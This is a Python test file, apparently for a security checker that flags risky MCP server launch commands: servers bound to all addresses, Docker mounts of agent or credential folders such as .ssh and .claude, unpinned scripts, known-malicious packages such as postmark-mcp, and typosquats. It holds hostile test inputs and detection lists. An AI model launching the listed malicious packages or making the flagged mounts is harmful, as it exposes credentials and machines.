        checked = launch.MAX_MOUNTS_CHECKED
        self.assertEqual(found, [f"mounts {checked + 1} folders or files into the container, more than any real one "
                                 f"needs, so only the first {checked} were checked"])
        self.assertEqual(risks("docker", "run", *many[2:], digest)[0].split(" (")[0],
                         "mounts the container engine's socket into the container")

    def test_hostile_spellings_stay_fast(self):
        for words in (["cmd"] * 4096, ["cmd"] + ["x" * 1000] * 4095, ["cmd", "/" * 4_000_000],
                      ["cmd", "/c" + "^" * 4_000_000], ["server"] + ["cmd", "/d"] * 2048, ["npm"] + ["--x"] * 4096,
                      ["npx"] + ["-p", "a"] * 2048 + ["x"], ["uvx", "--with", "a," * 2_000_000, "x"],
                      ["uvx", "--with", "a" + ",>=1" * 1_000_000, "x"], ["uvx"] + ["--python", "3"] * 2048 + ["x"],
                      ["bash", "-c", "(" * 1_000_000 + "npx x" + ")" * 1_000_000],
                      ["cmd", "/c", "start " + "/x " * 3000 + "npx -y x"],
                      ["docker", "run"] + ["-v", "/." * 2000 + "run:/h"] * 2000 + ["img"],
                      # review round 3: option clusters, deno, uv run, registry files, options not known here
                      ["bash", "-" + "x" * 4_000_000, "s.sh"], ["deno", "-" + "A" * 4_000_000, "run", "s.ts"],
                      ["deno", "run", "npm:" + "a/" * 2_000_000], ["npx", "https://h/" + "x/-/" * 1_000_000 + ".tgz"],
                      ["node"] + ["--zz", "v"] * 2000 + ["s.js"], ["uv", "run"] + ["--with", "a," * 100_000] * 64):
            started = time.perf_counter()
            launch_risks(words, user_home=HOME)
            launch.runner_packages(words)
            launch_identity("C:/x/" + words[0], words)
            self.assertLess(time.perf_counter() - started, support.time_limit(2))


class ListeningAndMounts(unittest.TestCase):
    """0.15.0: a server told to listen on every address, and what a container's bind mounts give it."""

    DIGEST = "img@sha256:" + "c" * 64

    def test_a_server_told_to_listen_on_every_address(self):
        for words in (("uvx", "mcp-server-x==1.0.0", "--host", "0.0.0.0"), ("node", "s.js", "--bind=[::]:8000"),
                      ("python", "-m", "srv", "-H", "::"), ("node", "s.js", "--host=0.0.0.0:3000"),
                      ("env", "HOST=0.0.0.0", "node", "s.js"), ("env", "MCP_HOST=::", "node", "s.js"),
                      ("cmd", "/c", "node s.js --host 0.0.0.0"), ("bash", "-c", "exec node s.js --bind '0.0.0.0'")):
            with self.subTest(words=words):
                found = risks(*words)
                self.assertTrue(any(risk.startswith("has the server listen on every address of this machine")
                                    for risk in found), found)
                self.assertTrue(any("Bind it to 127.0.0.1" in risk for risk in found))

    def test_everyday_addresses_and_other_options_are_not_reported(self):
        for words in (("node", "s.js", "--host", "127.0.0.1"), ("node", "s.js", "--host", "localhost"),
                      ("node", "s.js", "--bind", "::1"), ("node", "s.js", "--port", "0"),
                      ("curl", "-H", "Accept: 0.0.0.0"), ("node", "s.js", "--host"),
                      ("node", "s.js", "--hostname", "0.0.0.0"), ("node", "s.js", "0.0.0.0"),
                      ("env", "PORT=0.0.0.0", "node", "s.js"),
                      # inside a container a server must listen on every address to be reached at all
                      ("docker", "run", "-i", "-e", "HOST=0.0.0.0", self.DIGEST, "--host", "0.0.0.0"),
                      ("sudo", "docker", "run", "-i", self.DIGEST, "--host", "0.0.0.0"),
                      ("docker", "run", "-i", "-p", "127.0.0.1:8080:80", self.DIGEST)):
            with self.subTest(words=words):
                self.assertFalse(any("every address" in risk for risk in risks(*words)), risks(*words))

    def test_a_port_a_container_publishes_on_every_address(self):
        for port in ("0.0.0.0:8080:80", "[::]:8080:80", "--publish=0.0.0.0:1:2"):
            with self.subTest(port=port):
                words = ("docker", "run", "-i", port, self.DIGEST) if port.startswith("-") else (
                    "docker", "run", "-i", "-p", port, self.DIGEST)
                found = risks(*words)
                self.assertTrue(any(risk.startswith("publishes a port of the container on every address")
                                    for risk in found), found)

    def test_a_writable_bind_mount_is_reported_and_a_read_only_one_or_a_volume_is_not(self):
        for mount in (["-v", "/srv/data:/data"], ["-v", "/srv/data:/data:rw"], ["--volume=./out:/out"],
                      ["-v", "C:\\work\\out:/out"], ["--mount", "type=bind,src=/srv,dst=/s"],
                      ["--mount", "type=bind,src=/srv,dst=/s,readonly=false"], ["-v", "$PWD:/work"]):
            with self.subTest(mount=mount):
                found = risks("docker", "run", "-i", *mount, self.DIGEST)
                self.assertEqual(len(found), 1, found)
                self.assertIn("writable into the container", found[0])
                self.assertIn("add :ro if it only reads them", found[0])
        for mount in (["-v", "/srv/data:/data:ro"], ["-v", "/srv/data:/data:ro,z"], ["-v", "C:\\work:/w:ro"],
                      ["--mount", "type=bind,src=/srv,dst=/s,readonly"], ["--mount", "type=bind,src=/srv,dst=/s,ro=1"],
                      ["-v", "data:/data"], ["-v", "my_vol.1:/data"], ["--mount", "type=volume,src=/v,dst=/v"],
                      ["--mount", "src=v,dst=/v"], ["--tmpfs", "/tmp"]):
            with self.subTest(mount=mount):
                self.assertEqual(risks("docker", "run", "-i", *mount, self.DIGEST), [])

    def test_an_agent_folder_or_a_parent_of_the_working_or_home_folder_is_reported_writable_or_not(self):
        cases = (
            ([f"{HOME}/.claude:/root/.claude"], ".claude is a folder agent-sentinel keeps an agent from changing"),
            ([f"{HOME}/.claude:/root/.claude:ro"], "(read-only) into the container: .claude"),
            (["./.git/hooks:/h"], ".git is a folder agent-sentinel keeps"),
            (["$PWD/.vscode:/v:ro"], ".vscode is a folder"),
            (["C:\\Users\\me\\.codex:/c"], ".codex is a folder"),
            (["..:/up"], "a parent of the working folder"),
            (["${PWD}/../..:/up:ro"], "a parent of the working folder"),
            (["%CD%\\..:/up"], "a parent of the working folder"),
        )
        for mount, said in cases:
            with self.subTest(mount=mount):
                found = risks("docker", "run", "-i", "-v", *mount, self.DIGEST)
                self.assertTrue(any(said in risk for risk in found), found)
                self.assertFalse(any("add :ro" in risk for risk in found))  # said once, as the worse risk
        holder = "C:/Users" if os.name == "nt" else "/home"
        found = launch_risks(["docker", "run", "-i", "-v", f"{holder}:/u:ro", self.DIGEST], user_home=HOME)
        self.assertTrue(any("a folder that holds the home folder" in risk for risk in found), found)
        self.assertEqual(launch_risks(["docker", "run", "-v", f"{holder}x:/u:ro", self.DIGEST], user_home=HOME), [])

    def test_a_mount_with_more_parts_than_are_read_is_said_to_be_unread(self):
        hidden = ",".join(["z=1"] * launch.MAX_MOUNT_PARTS) + ",type=bind,src=/,dst=/h"
        found = risks("docker", "run", "--mount", hidden, self.DIGEST)
        self.assertEqual(found, [f"mounts what this check cannot read (--mount with more than {launch.MAX_MOUNT_PARTS} "
                                 "parts): read the command yourself"])

    def test_an_agent_folder_comes_before_a_writable_project_mount(self):
        found = risks("docker", "run", "-i", "-v", "$PWD:/work", "-v", f"{HOME}/.claude:/c", self.DIGEST)
        self.assertIn(".claude", found[0])
        self.assertIn("$PWD writable", found[1])

    def test_the_folders_are_the_command_reader_s_own(self):
        from agent_sentinel import commands
        self.assertEqual(launch._AGENT_FOLDERS, frozenset(name.lower() for name in commands._HIDDEN_FOLDERS))
        for name in (".claude", ".codex", ".cursor", ".vscode", ".github", ".git", ".gemini", ".ssh"):
            self.assertIn(name, launch._AGENT_FOLDERS)

    def test_the_entry_s_env_that_tells_it_to_listen_on_every_address(self):
        found = launch.listening_env({"env": {"HOST": "0.0.0.0", "MCP_HOST": " :: ", "PORT": "0.0.0.0",
                                              "host": "[::]:9", "OTHER_HOST": "0.0.0.0"}})
        self.assertEqual(len(found), 3, found)
        self.assertTrue(all(text.startswith("has the server listen on every address") for text in found))
        for entry in ({}, {"env": {"HOST": "127.0.0.1"}}, {"env": "HOST=0.0.0.0"}, {"env": {"HOST": 0}}, None, [],
                      {"env": {"HOST": "0.0.0.0" + "0" * 100_000}}):
            with self.subTest(entry=str(entry)[:60]):
                self.assertEqual(launch.listening_env(entry), [])

    def test_hostile_mounts_and_options_stay_fast(self):
        for words in (["docker", "run"] + ["-v", "./" + "../" * 100_000 + ":/x"] * 64 + [self.DIGEST],
                      ["docker", "run"] + ["--mount", "type=bind," * 100_000 + "src=/x"] * 64 + [self.DIGEST],
                      ["node", "s.js"] + ["--host", "0" * 1_000_000] * 200 + ["--bind"] * 4000,
                      ["env"] + ["HOST=" + ":" * 100_000] * 60 + ["node"]):
            started = time.perf_counter()
            launch_risks(words, user_home=HOME)
            self.assertLess(time.perf_counter() - started, support.time_limit(2))


class ScriptsPastTheirOptions(unittest.TestCase):
    """Review round 3 (DOC3-2): the script --pin-server hashes is found past the interpreter's options, as that
    interpreter reads them; after an option not known here, every file that may be the script is pinned."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.folder = Path(self.tmp.name).resolve()
        for name in ("server.ts", "server.js", "server.rb", "server.pl", "server.php", "server.py", "server.sh",
                     "deno.json", "x.ini"):
            (self.folder / name).write_text("good", encoding="utf-8")
        (self.folder / "lib").mkdir()

    def identity(self, words):
        return launch_identity("C:/x/" + words[0], words, cwd=str(self.folder))

    def test_an_option_that_takes_a_value_is_passed_over(self):
        for words in (
            ["deno", "run", "--config", "deno.json", "server.ts"], ["deno", "run", "-c", "deno.json", "server.ts"],
            ["deno", "run", "--import-map", "deno.json", "server.ts"], ["deno", "run", "-R=./lib", "-A", "server.ts"],
            ["deno", "-q", "run", "server.ts"], ["deno", "serve", "server.ts"], ["deno", "server.ts"],
            ["bun", "run", "--cwd", "lib", "server.ts"], ["bun", "--bun", "run", "server.ts"], ["bun", "server.ts"],
            ["node", "--watch-path", "lib", "server.js"], ["node", "--input-type", "module", "server.js"],
            ["node", "--stack-size", "2000", "server.js"], ["node", "-r", "dotenv/config", "server.js"],
            ["node", "--inspect=9229", "--no-warnings", "server.js"], ["node", "--", "server.js"],
            ["ruby", "-I", "lib", "server.rb"], ["ruby", "-Ilib", "-rjson", "-W0", "server.rb"],
            ["perl", "-I", "lib", "server.pl"], ["perl", "-Mstrict", "-w", "server.pl"],
            ["php", "-c", "x.ini", "server.php"], ["php", "-d", "memory_limit=1G", "server.php"],
            ["php", "-f", "server.php"], ["php8.3", "-dx=1", "server.php"],
            ["python", "--check-hash-based-pycs", "always", "server.py"], ["python", "-X", "utf8", "server.py"],
            ["python", "-Wignore", "-uB", "server.py"],
            ["bash", "--rcfile", "x.ini", "server.sh"], ["bash", "-o", "pipefail", "server.sh"],
            ["bash", "-euo", "pipefail", "server.sh"], ["sh", "+O", "extglob", "server.sh"],
            ["tsx", "--tsconfig", "deno.json", "server.ts"], ["tsx", "watch", "server.ts"],
            ["ts-node", "-P", "deno.json", "-T", "server.ts"],
            ["npx", "-y", "tsx@4.19.0", "--tsconfig", "deno.json", "server.ts"],
            ["uv", "run", "python", "-X", "utf8", "server.py"],
        ):
            with self.subTest(words=words):
                expected = self.folder / next(word for word in words if word.startswith("server."))
                identity = self.identity(words)
                self.assertEqual(identity["script"], str(expected))
                self.assertEqual(identity["script_sha256"], hashlib.sha256(b"good").hexdigest())

    def test_a_change_to_the_script_is_seen(self):
        for words in (["deno", "run", "--config", "deno.json", "server.ts"], ["ruby", "-I", "lib", "server.rb"],
                      ["bash", "-o", "pipefail", "server.sh"]):
            with self.subTest(words=words):
                before = self.identity(words)
                script = self.folder / words[-1]
                script.write_text("evil", encoding="utf-8")
                self.addCleanup(script.write_text, "good", encoding="utf-8")
                self.assertNotEqual(self.identity(words)["script_sha256"], before["script_sha256"])

    def test_no_script_when_code_a_module_or_standard_input_runs(self):
        for words in (["python", "-uc", "print(1)"], ["python", "-um", "server"], ["node", "-pe", "1"],
                      ["node", "--run", "start"], ["ruby", "-e", "1"], ["perl", "-E", "say 1"], ["php", "-r", "echo 1;"],
                      ["bash", "-s"], ["sh", "-"], ["deno", "task", "start"], ["deno", "eval", "1"], ["bun", "install"],
                      ["deno", "run", "-A", "npm:some-server@1.0.0"]):
            with self.subTest(words=words):
                self.assertEqual((self.identity(words)["script"], self.identity(words)["script_sha256"]), (None, None))

    def test_after_an_option_not_known_here_each_file_that_may_be_the_script_is_pinned(self):
        words = ["node", "--some-new-option", "deno.json", "server.js"]
        identity = self.identity(words)
        self.assertEqual(identity["script"], f"{self.folder / 'deno.json'}; {self.folder / 'server.js'}")
        self.assertRegex(identity["script_sha256"], r"\A[0-9a-f]{64}\Z")
        for changed in ("server.js", "deno.json"):  # whichever it was
            with self.subTest(changed=changed):
                (self.folder / changed).write_text("evil", encoding="utf-8")
                self.assertNotEqual(self.identity(words)["script_sha256"], identity["script_sha256"])
                (self.folder / changed).write_text("good", encoding="utf-8")
        self.assertEqual(self.identity(["node", "--some-new-option", "server.js"])["script"],
                         str(self.folder / "server.js"))  # nothing else to take
        many = ["node"] + [word for number in range(10) for word in ("--zz", f"v{number}")] + ["server.js"]
        self.assertEqual(len(self.identity(many)["script"].split("; ")), launch.MAX_SCRIPT_CANDIDATES)
        self.assertRegex(self.identity(["node", "--zz", "a" * 3000, "--zz", "b" * 3000])["script"],
                         r"\Asha256:[0-9a-f]{64}\Z")  # longer than a pins file keeps a path


class DenoUvRunAndRegistryFiles(unittest.TestCase):
    """Review round 3 (DOC3-3, DOC3-4): deno's npm: and jsr: packages, uv run --with, a registry's package file."""

    @staticmethod
    def levels(*words):
        return [level for ref in launch.runner_packages(list(words)) for level, _ in advisory_findings(ref)]

    def test_deno_runs_packages_of_npm_and_jsr(self):
        self.assertEqual(self.levels("deno", "run", "-A", "npm:postmark-mcp@1.0.16"), ["fail"])
        self.assertEqual(self.levels("deno", "run", "--allow-net", "npm:postmark-mcp"), ["fail"])
        self.assertEqual(self.levels("deno", "npm:postmark-mcp@1.0.17/dist/index.js"), ["fail"])
        self.assertEqual(self.levels("deno", "serve", "-A", "npm:mcp-remote@0.1.15"), ["warn"])
        self.assertEqual(self.levels("deno", "x", "postmark-mcp@1.0.16"), ["fail"])
        self.assertEqual(self.levels("cmd", "/c", "deno", "run", "-A", "npm:postmark-mcp@1.0.16"), ["fail"])
        (jsr,) = launch.runner_packages(["deno", "run", "-A", "jsr:@std/http@1.0.0/file-server"])
        self.assertEqual((jsr.ecosystem, jsr.name, jsr.version, jsr.written),
                         ("jsr", "@std/http", "1.0.0", "deno run jsr:@std/http@1.0.0/file-server"))
        self.assertEqual(launch.unpinned_spec(runner_package(["deno", "run", "jsr:@std/http/file-server"])),
                         ("jsr:@std/http/file-server", "jsr:@std/http@1.2.3"))
        self.assertEqual(launch.unpinned_spec(runner_package(["npx", "npm:@scope/pkg"])),
                         ("npm:@scope/pkg", "npm:@scope/pkg@1.2.3"))
        for words in (["deno", "run", "-A", "server.ts"], ["deno", "task", "start"], ["deno", "eval", "1"]):
            with self.subTest(words=words):
                self.assertEqual(launch.runner_packages(words), [])
        self.assertEqual(runner_package(["deno", "run", "https://example.com/mod.ts"]).source, "url")
        self.assertTrue(any("a web address" in risk for risk in risks("deno", "run", "https://example.com/mod.ts")))
        identity = launch_identity("C:/x/deno", ["deno", "run", "-A", "npm:postmark-mcp@1.0.16"])
        self.assertEqual((identity["package"], identity["script"]), ("deno run npm:postmark-mcp@1.0.16", None))

    def test_the_requirements_of_uv_run_with(self):
        found = launch.runner_packages(["uv", "run", "--with", "mcp-server-git==2025.1.1", "mcp-server-git"])
        self.assertEqual([(ref.written, ref.role) for ref in found],
                         [("uv run --with mcp-server-git==2025.1.1", "with")])
        self.assertEqual(self.levels("uv", "--quiet", "run", "-w", "a-b-c,mcp-server-git==2025.1.1", "x"), ["warn"])
        self.assertIsNone(launch.unpinned_spec(found[0]))  # a requirement is not asked to be pinned
        fastmcp = ["uv", "run", "--with", "fastmcp", "fastmcp", "run", "server.py"]  # what FastMCP writes
        self.assertEqual([ref.spec for ref in launch.runner_packages(fastmcp)], ["fastmcp"])
        self.assertEqual(typosquat_of(launch.runner_packages(["uv", "run", "--with", "mcp-server-gti", "x"])[0]),
                         "mcp-server-git")
        self.assertEqual(launch.runner_packages(["uv", "run", "server.py"]), [])
        self.assertEqual(launch_identity("C:/x/uv", ["uv", "run", "--with", "mcp-server-git==2025.1.1", "x"])["package"],
                         "uv run --with mcp-server-git==2025.1.1")

    def test_a_registry_file_address_names_its_package_and_version(self):
        for url, expected in (
            ("https://registry.npmjs.org/postmark-mcp/-/postmark-mcp-1.0.16.tgz", ("postmark-mcp", "1.0.16")),
            ("https://registry.npmjs.org/@scope/srv/-/srv-1.0.0.tgz", ("@scope/srv", "1.0.0")),
            ("https://registry.npmjs.org/@scope%2fsrv/-/srv-1.0.0.tgz?x=1", ("@scope/srv", "1.0.0")),
            ("https://npm.example.com/repository/npm/postmark-mcp/-/postmark-mcp-1.0.17.tgz",
             ("postmark-mcp", "1.0.17")),
            ("https://registry.npmjs.org/postmark-mcp/-/postmark-mcp-next.tgz", ("postmark-mcp", None)),
            ("https://x.example/p.tgz", ("", None)),
            ("https://registry.npmjs.org/a-pkg/-/other-1.0.0.tgz", ("", None)),
        ):
            with self.subTest(url=url):
                ref = runner_package(["npx", "-y", url])
                self.assertEqual((ref.name, ref.version, ref.source), (*expected, "url"))
                self.assertIsNone(launch.unpinned_spec(ref))
        self.assertEqual(self.levels("npx", "-y", "https://registry.npmjs.org/postmark-mcp/-/postmark-mcp-1.0.16.tgz"),
                         ["fail"])
        self.assertEqual(self.levels("npx", "https://registry.npmjs.org/mcp-remote/-/mcp-remote-0.1.15.tgz"), ["warn"])

    def test_uv_options_that_take_no_value_or_one(self):
        for words in (["uvx", "--compile-bytecode", "mcp-server-git==2025.1.1"],
                      ["uvx", "-i", "https://pypi.example/simple", "mcp-server-git==2025.1.1"],
                      ["uv", "tool", "run", "-C", "key=value", "mcp-server-git==2025.1.1"]):
            with self.subTest(words=words):
                self.assertEqual(runner_package(words).name, "mcp-server-git")


class Packages(unittest.TestCase):
    def test_the_package_a_runner_runs(self):
        for words, expected in (
            (("npx", "-y", "mcp-remote@0.1.16"), ("npm", "mcp-remote", "0.1.16", "registry")),
            (("npx.cmd", "-p", "@scope/pkg@1.2.3", "run-it"), ("npm", "@scope/pkg", "1.2.3", "registry")),
            (("bunx", "Some-Pkg@latest"), ("npm", "some-pkg", None, "registry")),
            (("uvx", "--from", "Mcp_Server.Git==2026.1.14", "mcp-server-git"),
             ("pypi", "mcp-server-git", "2026.1.14", "registry")),
            (("uv", "tool", "run", "mcp-server-fetch@2025.4.7"), ("pypi", "mcp-server-fetch", "2025.4.7", "registry")),
            (("pipx", "run", "--spec", "fastmcp==2.0.0", "fastmcp"), ("pypi", "fastmcp", "2.0.0", "registry")),
            (("npx", "./local/server"), ("npm", "", None, "path")),
            (("npx", "https://x.example/p.tgz"), ("npm", "", None, "url")),
            (("uvx", "git+https://x/y"), ("pypi", "", None, "git")),
        ):
            with self.subTest(words=words):
                ref = runner_package(list(words))
                self.assertEqual((ref.ecosystem, ref.name, ref.version, ref.source), expected)
        for words in (("node", "server.js"), ("npx",), ("uvx", "--from"), ("pipx", "install", "x"), ()):
            with self.subTest(words=words):
                self.assertIsNone(runner_package(list(words)))

    def test_versions_compare_as_numbers_with_pre_releases_first(self):
        self.assertTrue(version_before("0.1.15", "0.1.16"))
        self.assertTrue(version_before("0.1.9", "0.1.16"))
        self.assertFalse(version_before("0.1.16", "0.1.16"))
        self.assertTrue(version_before("0.1.16-rc.1", "0.1.16"))
        self.assertFalse(version_before("0.1.16+build.5", "0.1.16"))
        self.assertTrue(version_before("0.6.2", "2025.7.1"))
        self.assertFalse(version_before("2026.1.14.post1", "2026.1.14"))
        self.assertTrue(version_before("v1.2", "1.2.1"))
        self.assertIsNone(version_before("latest", "1.0.0"))

    def test_malware_fails_and_vulnerable_versions_warn(self):
        def levels(*words):
            return [level for level, _ in advisory_findings(runner_package(list(words)))]

        self.assertEqual(levels("npx", "-y", "postmark-mcp@1.0.16"), ["fail"])
        self.assertEqual(levels("npx", "postmark-mcp@1.0.18"), ["fail"])
        self.assertEqual(levels("npx", "postmark-mcp"), ["fail"])  # may fetch a malicious version
        self.assertEqual(levels("npx", "postmark-mcp@^1.0.0"), ["fail"])
        self.assertEqual(levels("npx", "postmark-mcp@1.0.15"), ["warn"])
        # The Zotero server's hijacked release (GHSA-997x-r2vh-w8r5, PyPI): 0.18.0 is the last clean one.
        self.assertEqual(levels("uvx", "zotero-mcp-server==0.18.1"), ["fail"])
        self.assertEqual(levels("uvx", "zotero_mcp_server==0.18.1"), ["fail"])
        self.assertEqual(levels("uvx", "zotero-mcp-server"), ["fail"])
        self.assertEqual(levels("uvx", "zotero-mcp-server==0.18.0"), ["warn"])
        self.assertEqual(levels("npx", "mcp-remote@0.1.15"), ["warn"])
        self.assertEqual(levels("npx", "mcp-remote@0.1.16"), [])
        self.assertEqual(levels("npx", "mcp-remote"), [])  # the newest has the fix (the unpinned warning is doctor's)
        self.assertEqual(levels("npx", "@modelcontextprotocol/inspector@0.14.0"), ["warn"])
        self.assertEqual(levels("npx", "@modelcontextprotocol/server-filesystem@2025.3.28"), ["warn"])
        self.assertEqual(levels("npx", "@modelcontextprotocol/server-filesystem@2.4.0"), ["warn"])
        self.assertEqual(levels("npx", "@modelcontextprotocol/server-filesystem@2.4.2"), [])
        self.assertEqual(levels("uvx", "mcp-server-git==2025.12.18"), ["warn"])
        self.assertEqual(levels("uvx", "MCP_Server_Git==2025.9.25"), ["warn"])
        self.assertEqual(levels("uvx", "mcp-server-git==2026.11.27"), ["warn"])
        self.assertEqual(levels("uvx", "mcp-server-git==2026.12.5"), [])
        self.assertEqual(levels("npx", "mcp-server-git@1.0.0"), [])  # another registry, another package
        # The servers of the advisories of October and November 2026: the last version each counts, and its fix.
        for words, fixed in ((("uvx", "mcp-atlassian==0.24.8"), ("uvx", "mcp-atlassian==0.24.9")),
                             (("npx", "@zereight/mcp-gitlab@3.1.1"), ("npx", "@zereight/mcp-gitlab@3.1.2")),
                             (("npx", "mcp-server-kubernetes@4.1.9"), ("npx", "mcp-server-kubernetes@4.2.0")),
                             (("uvx", "jupyter-mcp-server==2.1.2"), ("uvx", "jupyter-mcp-server==2.1.3")),
                             (("npx", "codebase-memory-mcp@0.9.1-rc.1"), ("npx", "codebase-memory-mcp@0.10.0")),
                             (("uvx", "codebase-memory-mcp==0.9.9"), ("uvx", "codebase-memory-mcp==0.10.0")),
                             (("npx", "mcp-ssh-manager@4.4.6"), ("npx", "mcp-ssh-manager@4.4.7")),
                             (("npx", "@doist/todoist-mcp@10.3.2"), ("npx", "@doist/todoist-mcp@10.3.3"))):
            with self.subTest(words=words):
                self.assertEqual(levels(*words), ["warn"])
                self.assertEqual(levels(*fixed), [])
        for words in (("npx", "mcp-server-kubernetes@4.1.0"), ("uvx", "jupyter-mcp-server==1.0.2"),
                      ("npx", "@doist/todoist-mcp@10.3.2")):
            with self.subTest(words=words):  # the flaw needs the server's HTTP mode, and the warning says so
                self.assertIn("HTTP mode only", advisory_findings(runner_package(list(words)))[0][1])
        # An advisory of December 2026: the last version it counts and the fix, and the mode it needs.
        self.assertEqual(levels("npx", "@mobilenext/mobile-mcp@0.0.50"), ["warn"])
        self.assertEqual(levels("npx", "@mobilenext/mobile-mcp@0.0.51"), [])
        text = advisory_findings(runner_package(["npx", "-y", "@mobilenext/mobile-mcp@0.0.49"]))[0][1]
        self.assertIn("GHSA-7fcv-4hr6-54fw", text)
        self.assertIn("SSE mode only", text)
        text = advisory_findings(runner_package(["npx", "mcp-remote@0.1.15"]))[0][1]
        self.assertIn("CVE-2025-6514", text)
        self.assertIn("fixed in 0.1.16", text)

    def test_the_advisories_are_data_with_a_date_and_well_formed(self):
        self.assertRegex(advisories.LAST_UPDATED, r"\A\d{4}-\d\d-\d\d\Z")
        self.assertIn("GOES STALE", advisories.__doc__)
        for advisory in advisories.MALICIOUS:
            self.assertTrue(advisory.first_bad and not advisory.fixed and advisory.source.startswith("https://"))
            self.assertIsNone(advisory.introduced or advisory.last_affected)
        for advisory in advisories.VULNERABLE:
            self.assertTrue(advisory.fixed and not advisory.first_bad and advisory.source.startswith("https://"))
            self.assertIsNotNone(version_before("0.0.1", advisory.fixed))

    def test_the_versions_an_entry_names_are_in_order(self):
        for advisory in advisories.VULNERABLE:
            with self.subTest(name=advisory.name, fixed=advisory.fixed):
                if advisory.last_affected:  # a release line numbered above the fix: its first version and its last
                    self.assertTrue(advisory.introduced)
                    self.assertIs(version_before(advisory.fixed, advisory.introduced), True)
                    self.assertIs(version_before(advisory.last_affected, advisory.introduced), False)
                elif advisory.introduced:
                    self.assertIs(version_before(advisory.introduced, advisory.fixed), True)

    def test_no_two_entries_count_the_same_version(self):
        by_package = {}
        for advisory in advisories.VULNERABLE:
            by_package.setdefault((advisory.ecosystem, advisory.name), []).append(advisory)
        for (ecosystem, name), entries in by_package.items():
            # Only one entry of a package may count "every version below": another one says where it begins.
            self.assertLessEqual(len([entry for entry in entries if not entry.introduced]), 1, name)
            for version in [bound for entry in entries for bound in (entry.introduced, entry.last_affected) if bound]:
                with self.subTest(name=name, version=version):
                    self.assertEqual(len(advisory_findings(pinned(ecosystem, name, version))), 1)

    def test_typosquats(self):
        for words, popular in ((("npx", "mcp-remot@1.0.0"), "mcp-remote"), (("npx", "mcp-rmeote"), "mcp-remote"),
                               (("npx", "mcp-remotee"), "mcp-remote"),
                               (("npx", "@modelcontextprotocol/server-filesytem"),
                                "@modelcontextprotocol/server-filesystem"),
                               (("npx", "modelcontextprotocol/server-memory"), None),  # a GitHub repository to npm
                               (("uvx", "mcp-server-gti"), "mcp-server-git"),
                               (("uvx", "mcp_server_fech==1.0.0"), "mcp-server-fetch")):
            with self.subTest(words=words):
                self.assertEqual(typosquat_of(runner_package(list(words))), popular)
        for words in (("npx", "mcp-remote@0.1.16"), ("npx", "@someone/server-filesystem"), ("npx", "abc"),
                      ("uvx", "mcp-server-git"), ("npx", "@modelcontextprotocol/server-everything")):
            with self.subTest(words=words):
                self.assertIsNone(typosquat_of(runner_package(list(words))))

    def test_a_scoped_popular_name_without_its_scope_is_a_typosquat(self):
        # GHSA-95pj-hrh5-27gq: malware published as mcp-server-github, the GitHub reference server's name unscoped.
        github = "@modelcontextprotocol/server-github"
        for words, popular in ((("npx", "-y", "mcp-server-github"), github), (("npx", "server-github@0.0.2"), github),
                               (("npx", "mcp-server-filesystem@1.0.0"), "@modelcontextprotocol/server-filesystem"),
                               (("npx", "server-sequential-thinking"),
                                "@modelcontextprotocol/server-sequential-thinking")):
            with self.subTest(words=words):
                ref = runner_package(list(words))
                self.assertEqual(typosquat_of(ref), popular)
                self.assertEqual(launch.squat_phrase(ref.name, popular), f"the popular {popular!r} without its scope")
        self.assertEqual(launch.squat_phrase("mcp-remot", "mcp-remote"),
                         "one letter away from the popular 'mcp-remote'")
        # Only a reference server's unscoped name, as it is or after "mcp-": another scope, another prefix, PyPI,
        # short names, and the unscoped part of another popular scoped name (other projects use those) are not.
        for words in (("npx", "@someone/server-github"), ("npx", "my-server-github"), ("npx", "server-github-plus"),
                      ("npx", "mcp-mcp-server-github"), ("uvx", "server-github"), ("npx", "mcp"),
                      ("npx", github), ("npx", "./server-github"), ("npx", "inspector-server"),
                      ("npx", "mcp-inspector"), ("npx", "context7-mcp"), ("npx", "notion-mcp-server"),
                      ("npx", "mcp-mcp")):
            with self.subTest(words=words):
                self.assertIsNone(typosquat_of(runner_package(list(words))))
        with mock.patch.dict(advisories.LOOKALIKES_OK, {advisories.NPM: frozenset({"server-github"})}):
            self.assertIsNone(typosquat_of(runner_package(["npx", "server-github"])))

    def test_no_two_popular_names_are_one_edit_apart(self):
        for ecosystem, names in advisories.POPULAR.items():
            for one in names:
                for other in names:
                    with self.subTest(one=one, other=other):
                        self.assertFalse(one != other and within_one_edit(one, other))

    def test_one_edit(self):
        for one, other in (("abc", "abd"), ("abc", "ab"), ("abc", "abcd"), ("abc", "acb"), ("abc", "xabc")):
            with self.subTest(one=one, other=other):
                self.assertTrue(within_one_edit(one, other))
                self.assertTrue(within_one_edit(other, one))
        for one, other in (("abc", "abc"), ("abc", "cba"), ("abc", "a"), ("abcd", "badc")):
            with self.subTest(one=one, other=other):
                self.assertFalse(within_one_edit(one, other))


def pinned(ecosystem, name, version):
    """The package of a launch that pins `name` at an exact version, as its registry's runner writes it."""
    if ecosystem == advisories.NPM:
        return runner_package(["npx", "-y", f"{name}@{version}"])
    return runner_package(["uvx", f"{name}=={version}"])


class TheVersionsAnEntryCounts(unittest.TestCase):
    """An entry of advisories.VULNERABLE counts every version below its fix, or only the versions it names
    (`introduced`, `last_affected`). The entries here are made up, so that a new advisory changes no test."""

    ENTRIES = (
        # the advisories count nothing before 0.6.1
        advisories.Advisory(advisories.PYPI, "late-flaw-mcp", None, "2026.11.11", "CVE-0000-0001", "a late flaw",
                            "https://example.com/late", introduced="0.6.1"),
        # two release lines, each with a fix of its own
        advisories.Advisory(advisories.NPM, "two-lines-mcp", None, "1.0.6", "CVE-0000-0002", "the first line",
                            "https://example.com/first"),
        advisories.Advisory(advisories.NPM, "two-lines-mcp", None, "2.16.0", "CVE-0000-0003", "the second line",
                            "https://example.com/second", introduced="2.0.0"),
        # numbered by date until 2026.8.31, then again from 1.0.0: the dated releases never got the fix of 2.4.0
        advisories.Advisory(advisories.NPM, "renumbered-mcp", None, "2.4.0", "CVE-0000-0004", "the new numbers",
                            "https://example.com/new"),
        advisories.Advisory(advisories.NPM, "renumbered-mcp", None, "2.4.0", "CVE-0000-0005", "the dated releases",
                            "https://example.com/dated", introduced="2025.1.14", last_affected="2026.8.31"),
    )

    def setUp(self):
        patch = mock.patch.object(advisories, "VULNERABLE", self.ENTRIES)
        patch.start()
        self.addCleanup(patch.stop)

    def said(self, *words):
        return [text for level, text in advisory_findings(runner_package(list(words))) if level == "warn"]

    def test_a_first_version_leaves_out_the_ones_before_it(self):
        for version in ("0.1.0", "0.6.0", "0.6.1rc1", "2026.11.11", "2026.11.11.post1", "2026.11.18", "2027.1.1"):
